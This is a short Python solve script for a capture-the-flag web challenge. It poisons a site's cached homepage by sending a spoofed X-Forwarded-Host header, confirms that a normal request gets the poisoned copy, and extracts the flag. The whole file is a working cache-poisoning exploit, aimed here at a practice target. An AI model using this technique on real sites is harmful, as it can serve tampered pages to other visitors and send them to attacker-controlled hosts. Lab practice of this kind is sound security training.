#!/usr/bin/env python3
"""Poison the per-reader cached homepage with X-Forwarded-Host."""

from __future__ import annotations

import argparse
import re

import requests


BASE = "https://poisoned-well.pointeroverflowctf.com"


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("token", help="fresh POISON1 token from the challenge page")
    parser.add_argument("--host", default="cache-poisoned.example", help="host to cache")
    args = parser.parse_args()

    with requests.Session() as session:
        login = session.post(f"{BASE}/login", data={"token": args.token}, timeout=15)
        login.raise_for_status()
        if not session.cookies.get("session"):
            raise RuntimeError("login did not issue a reader session")

        session.get(f"{BASE}/reset", timeout=15).raise_for_status()
        poison = session.get(
            f"{BASE}/", headers={"X-Forwarded-Host": args.host}, timeout=15
        )
        poison.raise_for_status()
        if poison.headers.get("X-Cache") != "MISS":
            raise RuntimeError("poison request did not populate a new cache entry")

        # Request normally: this must now be the cache hit with the poisoned host.
        cached = session.get(f"{BASE}/", timeout=15)
        cached.raise_for_status()
        if args.host not in cached.text:
            raise RuntimeError("normal request was not served the poisoned response")

        verified = session.get(f"{BASE}/verify", timeout=15)
        verified.raise_for_status()
        match = re.search(r"POCTF\{[^}]+\}", verified.text)
        if not match:
            raise RuntimeError(f"verification failed: {verified.text}")
        print(f"[+] FLAG: {match.group(0)}")


if __name__ == "__main__":
    main()
